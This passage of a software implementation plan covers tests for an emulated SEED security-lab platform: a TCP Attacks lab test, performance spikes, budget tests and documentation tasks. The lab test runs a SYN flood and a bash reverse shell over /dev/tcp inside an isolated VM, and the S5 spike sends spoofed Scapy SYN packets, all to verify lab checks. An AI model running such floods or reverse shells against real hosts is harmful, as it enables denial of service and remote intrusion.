import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { LABS_DIR, loadLab } from "../../src/lab/load.ts";
import { run, sh } from "../../src/vm/boot.ts";
import { runCheck, startLab, type LabVm } from "../../src/vm/lab.ts";

describe("TCP Attacks lab", { timeout: 1_200_000 }, () => {
  let m: LabVm;
  before(async () => {
    m = await startLab(await loadLab(join(LABS_DIR, "tcp-attacks")));
    assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
  });
  after(async () => {
    await m?.close();
  });

  test("telnet from a user to the victim logs in as seed", async () => {
    const r = await run(
      m.vm,
      `ip netns exec user1 bash -c '{ sleep 5; printf "seed\\r\\n"; sleep 5; printf "dees\\r\\n"; sleep 8; printf "echo LOGIN-OK-\\$((6*7))\\r\\n"; sleep 4; printf "exit\\r\\n"; sleep 2; } | timeout 60 telnet 10.9.0.5'`,
      { timeoutMs: 120_000 },
    );
    assert.match(r.stdout, /LOGIN-OK-42/, r.stdout + r.stderr);
  });

  test("SEED's C SYN flood fills the victim's queue (check 01)", async () => {
    await sh(m.vm, "cd /tmp && gcc -o synflood /opt/seed/lab/files/volumes/synflood.c", { timeoutMs: 120_000 });
    await sh(m.vm, "ip netns exec victim ip tcp_metrics flush; (timeout 40 /tmp/synflood 10.9.0.5 23 > /dev/null 2>&1 &)");
    let result = await runCheck(m, "01");
    for (let i = 0; i < 15 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 2000));
      result = await runCheck(m, "01");
    }
    assert.ok(result.passed, result.hint);
  });

  test("a reverse shell from the victim passes check 04", async () => {
    await sh(m.vm, "(sleep 30 | nc -lnv 10.9.0.1 9090 > /dev/null 2>&1 &)");
    await sh(m.vm, "sleep 1; (ip netns exec victim setsid bash -c '/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1' > /dev/null 2>&1 &)");
    let result = await runCheck(m, "04");
    for (let i = 0; i < 10 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 1000));
      result = await runCheck(m, "04");
    }
    assert.ok(result.passed, result.hint);
  });
});
```

Task 12 (S5) measures how fast Scapy sends packets.

- [ ] **Step 5: Run the content, smoke and lab tests**

```bash
npm test
node --test test/vm/labs-smoke.test.ts test/vm/lab-tcp-attacks.test.ts
```

Expected: everything passes. If check 01 never passes, print `ss -Hltn` and `ss -Hn state syn-recv` in the victim: the listen backlog of `inetd` caps the queue. Report the numbers before changing the check.

- [ ] **Step 6: Commit**

```bash
git add labs/tcp-attacks test/vm/lab-tcp-attacks.test.ts
git commit -m "feat: pilot lab TCP Attacks

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 12: Spike S5, compute under emulation

**Files:**
- Create: `src/budgets.ts`, `src/measure.ts`
- Test: `test/measure.test.ts`, `test/vm/s5-compute.test.ts`

**Interfaces:**
- Produces:
  ```ts
  // src/budgets.ts
  const SLACK: number   // Number(process.env.WEBSEED_BUDGET_SLACK ?? "1"): scales time budgets on slower machines
  const BUDGET: { fetchBeforePromptBytes: 40_000_000; promptWarmMs: 3_000; promptFirstMs: 15_000; checkMs: 5_000;
    setupMs: Record<Category, number> /* 5000, 5000, 10000, 60000 */; compileMs: 10_000 }
  // src/measure.ts
  const MEASUREMENTS_DIR: string   // out/measurements
  function record(name: string, key: string, data: object): void  // merges into out/measurements/<name>.json
  ```

S5's pass condition (spec): compiling a lab program takes under 10 s, and scapy's import time is recorded. This task also records how fast Scapy sends packets, which sets how many copies of Task 1.1's Python flood a student needs. `md5collgen` is measured with the MD5 Collision lab (M2), which adds it to the disk. This spike also checks that `gdb` works under kwemu, which later software labs need.

- [ ] **Step 1: Write the failing test for `record`**

`test/measure.test.ts`:

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, rmSync } from "node:fs";
import { join } from "node:path";
import { MEASUREMENTS_DIR, record } from "../src/measure.ts";

test("record merges entries into out/measurements/<name>.json", () => {
  const file = join(MEASUREMENTS_DIR, "unit-test.json");
  rmSync(file, { force: true });
  record("unit-test", "a", { ms: 1 });
  record("unit-test", "b", { ms: 2 });
  const data = JSON.parse(readFileSync(file, "utf8"));
  assert.equal(data.a.ms, 1);
  assert.equal(data.b.ms, 2);
  assert.match(data.b.at, /^\d{4}-\d\d-\d\dT/);
  rmSync(file);
});
```

- [ ] **Step 2: Run it to see it fail, then implement both modules**

Run: `node --test test/measure.test.ts`. Expected: FAIL, cannot find module.

`src/measure.ts`:

```ts
// Measurements from the VM tests (budgets and spikes), kept in out/measurements/.
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { OUT } from "./paths.ts";

export const MEASUREMENTS_DIR = join(OUT, "measurements");

/** Merges `data` (with the time) into out/measurements/<name>.json under `key`. */
export function record(name: string, key: string, data: object): void {
  mkdirSync(MEASUREMENTS_DIR, { recursive: true });
  const file = join(MEASUREMENTS_DIR, `${name}.json`);
  const all = existsSync(file) ? JSON.parse(readFileSync(file, "utf8")) : {};
  all[key] = { ...data, at: new Date().toISOString() };
  writeFileSync(file, `${JSON.stringify(all, null, 2)}\n`);
}
```

`src/budgets.ts`:

```ts
// The performance budgets of spec section 10, for the VM tests.
import type { Category } from "./lab/manifest.ts";

/** Scales the time budgets for slower machines (CI): WEBSEED_BUDGET_SLACK=2 doubles them. */
export const SLACK = Number(process.env.WEBSEED_BUDGET_SLACK ?? "1");

export const BUDGET = {
  fetchBeforePromptBytes: 40_000_000,
  promptWarmMs: 3_000,
  promptFirstMs: 15_000,
  checkMs: 5_000,
  setupMs: { crypto: 5_000, software: 5_000, network: 10_000, web: 60_000 } as Record<Category, number>,
  /** Spike S5: compiling a lab program. */
  compileMs: 10_000,
};
```

Run: `node --test test/measure.test.ts`. Expected: PASS.

- [ ] **Step 3: Write the S5 test**

`test/vm/s5-compute.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { nodeFs } from "unkernel/node";
import { BUDGET, SLACK } from "../../src/budgets.ts";
import { record } from "../../src/measure.ts";
import { ROOT } from "../../src/paths.ts";
import { bootVm, run, sh, type Vm } from "../../src/vm/boot.ts";

describe("S5: compute under emulation", { timeout: 1_800_000 }, () => {
  let m: Vm;
  before(async () => {
    m = await bootVm({ memoryMiB: 512, cpus: 2, mounts: { "/opt/labs": { fs: nodeFs(join(ROOT, "labs")), readOnly: true } } });
  });
  after(async () => {
    await m?.stop();
  });

  test("compiling a lab program takes under 10 s", async () => {
    const dynamic = await run(m.vm, "cd /tmp && gcc -o synflood /opt/labs/tcp-attacks/files/volumes/synflood.c", { timeoutMs: 300_000 });
    assert.equal(dynamic.exitCode, 0, dynamic.stderr);
    const staticBuild = await run(m.vm, "cd /tmp && gcc -static -o synflood-static /opt/labs/tcp-attacks/files/volumes/synflood.c", { timeoutMs: 300_000 });
    assert.equal(staticBuild.exitCode, 0, staticBuild.stderr);
    const stack = await run(m.vm, "cd /tmp && gcc -DBUF_SIZE=100 -DSHOW_FP -z execstack -fno-stack-protector -static -o stack-L1 /opt/labs/buffer-overflow-arm64/files/server-code/stack.c", { timeoutMs: 300_000 });
    assert.equal(stack.exitCode, 0, stack.stderr);
    const ms = { synflood: dynamic.ms, synfloodStatic: staticBuild.ms, stackStatic: stack.ms };
    console.log("gcc (ms):", ms);
    record("s5", "compile", ms);
    assert.ok(dynamic.ms <= BUDGET.compileMs * SLACK, `gcc synflood.c took ${Math.round(dynamic.ms)} ms`);
  });

  test("records scapy's import time", async () => {
    const cold = await run(m.vm, "python3 -c 'import scapy.all'", { timeoutMs: 300_000 });
    assert.equal(cold.exitCode, 0, cold.stderr);
    const warm = await run(m.vm, "python3 -c 'import scapy.all'", { timeoutMs: 300_000 });
    console.log(`import scapy.all: ${Math.round(cold.ms)} ms cold, ${Math.round(warm.ms)} ms warm`);
    record("s5", "scapyImport", { coldMs: cold.ms, warmMs: warm.ms });
  });

  test("records how fast Scapy sends packets", async () => {
    // A dummy interface gives the packets a route; nothing receives them.
    const r = await sh(m.vm, `ip link add seed0 type dummy && ip link set seed0 up && ip addr add 10.9.0.1/24 dev seed0 && python3 -c '
import time
from scapy.all import IP, TCP, send
pkt = IP(src="10.9.0.99", dst="10.9.0.5")/TCP(dport=23, flags="S")
t = time.time()
send(pkt, count=200, verbose=0)
print(round(200 / (time.time() - t), 1))'`, { timeoutMs: 300_000 });
    const perSecond = Number(r.trim());
    console.log(`scapy send(): ${perSecond} packets/s`);
    record("s5", "scapySend", { perSecond });
    assert.ok(perSecond > 0);
  });

  test("gdb can stop a program at a breakpoint", async () => {
    const out = await sh(m.vm, "cd /tmp && printf 'int main(void) { return 0; }\\n' > g.c && gcc -g -o g g.c && gdb -batch -ex 'break main' -ex run -ex 'info registers pc' ./g 2>&1", { timeoutMs: 300_000 });
    assert.match(out, /Breakpoint 1, main/);
  });
});
```

- [ ] **Step 4: Run it**

Run: `node --test test/vm/s5-compute.test.ts`
Expected: 4 tests pass. Report the printed times and the Scapy rate. If `gdb` fails, record what it printed: later labs (Format String, Set-UID) depend on it, so report it as a spike result.

- [ ] **Step 5: Commit**

```bash
git add src/budgets.ts src/measure.ts test/measure.test.ts test/vm/s5-compute.test.ts
git commit -m "test: spike S5, compile and Python times under emulation

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 13: Budget tests

**Files:**
- Test: `test/vm/budgets.test.ts`

**Interfaces:**
- Consumes: `BUDGET`, `SLACK` (Task 12); `record` (Task 12); `MEMORY_BUDGET_MIB` (Task 2); `loadLabs` (Task 3); `startLab`, `runCheck` (Task 8).

Spec section 13: for each lab under Node, measure the bytes read from the disk up to the prompt, the time to the prompt, `setup.sh`'s time and each check's time, and compare them with section 10.
- **First visit:** a fresh data disk, compared with the 15 s first-visit prompt budget and the 40 MB fetch budget.
- **Warm:** a restart on the same data disk, compared with the 3 s budget.

- [ ] **Step 1: Write the test**

`test/vm/budgets.test.ts`:

```ts
import { describe, test } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { BUDGET, SLACK } from "../../src/budgets.ts";
import { MEMORY_BUDGET_MIB } from "../../src/lab/manifest.ts";
import { loadLabs } from "../../src/lab/load.ts";
import { record } from "../../src/measure.ts";
import { runCheck, startLab } from "../../src/vm/lab.ts";

for (const lab of await loadLabs()) {
  const { id, category, vm, tasks } = lab.manifest;
  describe(`budgets: ${id}`, { timeout: 1_200_000 }, () => {
    test("meets spec section 10", async () => {
      assert.ok(vm.memoryMiB <= MEMORY_BUDGET_MIB[category]);
      const dir = await mkdtemp(join(tmpdir(), `webseed-budget-${id}-`));
      const data = join(dir, "data.img");
      try {
        const first = await startLab(lab, { dataDisk: data });
        const checks: Record<string, number> = {};
        try {
          assert.equal(first.setup.exitCode, 0, first.setup.stdout + first.setup.stderr);
          for (const t of tasks.filter((t) => t.check)) checks[t.id] = (await runCheck(first, t.id)).ms;
        } finally {
          await first.close();
        }
        const warm = await startLab(lab, { dataDisk: data });
        await warm.close();
        const row = {
          memoryMiB: vm.memoryMiB,
          bytesReadAtPrompt: first.bytesReadAtPrompt,
          promptFirstMs: first.promptMs,
          promptWarmMs: warm.promptMs,
          setupFirstMs: first.setup.ms,
          setupWarmMs: warm.setup.ms,
          checks,
        };
        console.log(id, row);
        record("budgets", id, row);
        assert.ok(first.bytesReadAtPrompt <= BUDGET.fetchBeforePromptBytes, `read ${first.bytesReadAtPrompt} bytes before the prompt`);
        assert.ok(first.promptMs <= BUDGET.promptFirstMs * SLACK, `first prompt after ${Math.round(first.promptMs)} ms`);
        assert.ok(warm.promptMs <= BUDGET.promptWarmMs * SLACK, `warm prompt after ${Math.round(warm.promptMs)} ms`);
        assert.ok(first.setup.ms <= BUDGET.setupMs[category] * SLACK, `setup.sh took ${Math.round(first.setup.ms)} ms`);
        for (const [task, ms] of Object.entries(checks)) assert.ok(ms <= BUDGET.checkMs * SLACK, `check ${task} took ${Math.round(ms)} ms`);
      } finally {
        await rm(dir, { recursive: true, force: true });
      }
    });
  });
}
```

- [ ] **Step 2: Run it**

Run: `node --test test/vm/budgets.test.ts`
Expected: one test per lab, all passing, with each lab's row printed. A miss is a finding, not something to tune away. Do not raise a budget or set `WEBSEED_BUDGET_SLACK` locally. Report the row, and which mitigation from spec section 10 applies:
- **Too many bytes read before the prompt:** boot-ordered packing with unkernel's distro header in `pack.sh`.
- **A slow `setup.sh`:** profile it with `bash -x` and timestamps.

- [ ] **Step 3: Commit**

```bash
git add test/vm/budgets.test.ts
git commit -m "test: performance budgets for every lab

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 14: Private solutions repository, S4 and reference solutions

**Files:** all inside `solutions/`, a separate git repository that this repository ignores. The work is specified in `solutions/PLAN.md`, written alongside this plan, so that no exploit appears in the public repository.

- [ ] **Step 1: Confirm `solutions/` is ignored**

Run: `git check-ignore solutions/PLAN.md`
Expected: prints `solutions/PLAN.md`.

- [ ] **Step 2: Follow `solutions/PLAN.md`**

It creates the repository, the S4 spike test and the reference solutions for every check of the three pilot labs. Commit inside `solutions/` only. Never `git add` anything from `solutions/` in the main repository.

- [ ] **Step 3: Report**

Report S4's result: Level 1 works end to end, and the attack fails with a non-executable stack, with StackGuard, and with ASLR on. Also report which checks the reference solutions pass.

---

### Task 15: Documentation and the spec

**Files:**
- Modify: `README.md`, `docs/superpowers/specs/2026-12-17-webseed-design.md`

- [ ] **Step 1: Record the spike results and measurements in the spec**

Read `out/measurements/*.json` and the reports from Tasks 6, 7, 10, 12, 13 and 14. In the spec:
- **Section 5.3:** replace the size estimate with the measured size of `seed.erofs`, dated. Note which labs are not on the disk yet.
- **Section 14:** under the M0 table, add a "Results" list. For S2, S4 and S5, give pass or fail with the date and the key numbers (compile time, scapy import time, Scapy packets per second, gdb). For S1, say what Plan 1 covered: the disk built and booted under Node, plus the bytes read before the prompt. The browser half of S1 is Plan 2.
- **Section 9:** if a spike changed a lab's status, update its row.

Keep the spec's style: plain, dated, and no claims beyond the measurements.

- [ ] **Step 2: Extend the README**

Add a "Layout" section, two or three lines per top-level directory as in this plan's File Structure. Also add a "Testing" section: which tests need the disk, that VM tests take minutes, and `WEBSEED_DISK` and `WEBSEED_BUDGET_SLACK`.

- [ ] **Step 3: Run everything once more**

```bash
npm test && npm run typecheck && npm run test:vm
```

Expected: all pass. `test:vm` takes a long time, so run it in the background.

- [ ] **Step 4: Commit**

```bash
git add README.md docs/superpowers/specs/2026-12-17-webseed-design.md
git commit -m "docs: record Plan 1's measurements and spike results

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```
